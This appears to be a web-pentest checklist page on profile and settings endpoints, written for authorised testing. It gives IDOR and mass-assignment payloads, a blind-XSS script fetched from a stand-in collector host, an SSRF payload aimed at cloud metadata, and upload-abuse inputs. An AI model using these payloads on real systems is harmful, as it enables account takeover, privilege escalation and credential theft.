<!-- status: done -->
## WEB-FXN-12 · Profile / settings update {#web-fxn-12}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-IAM-03](#web-iam-03) · **🔧 Payload bank** [→21](#web-hunt-21) · [→45](#web-hunt-45) · [→34](#web-hunt-34) · **Checks** 11 (5×P1, 4×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Identity/Authz · the account-settings surface — comprehensive, step-by-step. Benign proof only, on two accounts you control. Tooling: Burp (Proxy/Repeater), your collector.

### Checks (priority order)

#### 🔴 **P1** Update another user's profile (IDOR)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the update request carries a user/account id.

1. Capture your own profile/settings update in Burp.
2. In Repeater, swap the user_id/id to account B and change a BENIGN field (e.g. display name) first.
3. Load B's profile to confirm the write landed; only then consider sensitive fields.

~~~~text
PAYLOAD: POST /account {"user_id":<VICTIM>,"display_name":"x"}
~~~~

**Confirm:** you edit another user's profile via your session.  
**Escalate:** write-IDOR → cross-user tamper / ATO when it includes email.

#### 🔴 **P1** Self-grant via settings (mass assignment)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the settings update binds the request body to the user model.

1. Capture your settings-save; append privileged keys the UI never shows.
2. Try both form and JSON bodies (binders differ).
3. Re-read your profile/account on a fresh request to see what persisted.

~~~~text
PAYLOAD: {"role":"admin","is_admin":true,"plan":"enterprise","email_verified":true,"credits":9999,"2fa_required":false}
~~~~

**Confirm:** a privileged attribute persists on a fresh read.  
**Escalate:** self-privesc / billing bypass.

#### 🔴 **P1** Sensitive-field change without re-auth
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** settings include email/phone/password/2FA/recovery.

1. Change a contact/credential/recovery field with NO current-password prompt.
2. Confirm the change lands server-side (re-read), since this is the hinge of ATO chains.

~~~~text
PAYLOAD: change email/phone/recovery with no current_password
~~~~

**Confirm:** a sensitive field changes with no step-up.  
**Escalate:** ATO-chain hinge (→ reset / recovery takeover).

#### 🟠 **P2** Stored / blind XSS in profile fields
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** name/bio/company/website renders to other users or staff.

1. Plant a blind-XSS payload with a unique marker in EACH field; complete the update.
2. Use a self-hosted collector and wait for a staff/other-user render.

~~~~text
PAYLOAD: bio = '"><script src=//YOUR-COLLECTOR/x.js></script> · website = javascript:import('//YOUR-COLLECTOR/x.js')
~~~~

**Confirm:** the collector fires in a staff/user context.  
**Escalate:** stored / admin-panel XSS → session theft.

#### 🟠 **P2** SSRF via profile URL fields
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** settings take a URL fetched server-side (avatar-by-URL, website preview, webhook, integration base_url).

1. Set the URL field to your collector and confirm the server fetches it (OOB).
2. Then point it at cloud metadata / an internal host and watch the response/timing.
3. If filtered, try [::1], decimal IP, a redirect to internal, DNS rebinding.

~~~~text
PAYLOAD: avatar_url=http://169.254.169.254/latest/meta-data/ · website=http://YOUR-COLLECTOR
~~~~

**Confirm:** the server fetches your URL or an internal resource.  
**Escalate:** SSRF → cloud creds / internal access.

#### 🟠 **P2** Avatar / file upload abuse via settings
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the profile has an image/file upload.

1. Run the full File-upload playbook here: SVG/HTML XSS, EXIF/metadata retention, path traversal in filename, content-type bypass, upload-from-URL SSRF.
2. Confirm whichever fires with a benign marker.

~~~~text
PAYLOAD: SVG <svg onload=...> · image with GPS EXIF · ../ in filename
~~~~

**Confirm:** the upload yields XSS / metadata leak / traversal.  
**Escalate:** stored XSS / data leak (see the File-upload page).

#### 🟠 **P2** Preference / flag tampering (privacy, notifications)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** settings toggle privacy/visibility/consent flags.

1. Tamper a visibility/privacy flag for yourself; re-read to confirm it changed.
2. Combine with the IDOR above to flip a flag on another user (e.g. make their profile public).

~~~~text
PAYLOAD: {"profile_public":true,"user_id":<VICTIM>}
~~~~

**Confirm:** you flip a privacy/visibility flag out of scope.  
**Escalate:** privacy violation / cross-user exposure.

#### 🟡 **P3** Parameter pollution / content-type confusion
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the settings field set is enforced one way.

1. Duplicate params and send array/object forms so validator and binder read different copies.
2. Switch the Content-Type (form ↔ JSON ↔ multipart) to smuggle a field past validation.
3. Re-read to see which copy/type the server persisted.

~~~~text
PAYLOAD: role=user&role=admin · role[]=admin · resend the form body as JSON with the extra key
~~~~

**Confirm:** a polluted/retyped field changes the account.  
**Escalate:** mass-assignment / validation bypass.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** Mass-assignment privesc on profile update
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the update binds the body to the user object.

1. Capture the profile-save request; add privileged fields the UI omits.
2. Re-read your profile to see what stuck.

~~~~text
PAYLOAD: {"role":"admin","is_admin":true,"email_verified":true,"org_id":<victim_org>,"plan":"enterprise"}
~~~~

**Impact:** privesc / org takeover.

#### 🔴 **P1** IDOR — update other users' profile / details · H1 #2586662 (DoD) · #1250037 (Stripe, $3,000)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the update request carries a trusted id/user_id.

1. Swap the identifier to the victim; change a benign field first to prove write.

**Confirm:** another user's record changes via your session.  
**Impact:** IDOR → data tamper / ATO when it includes email.
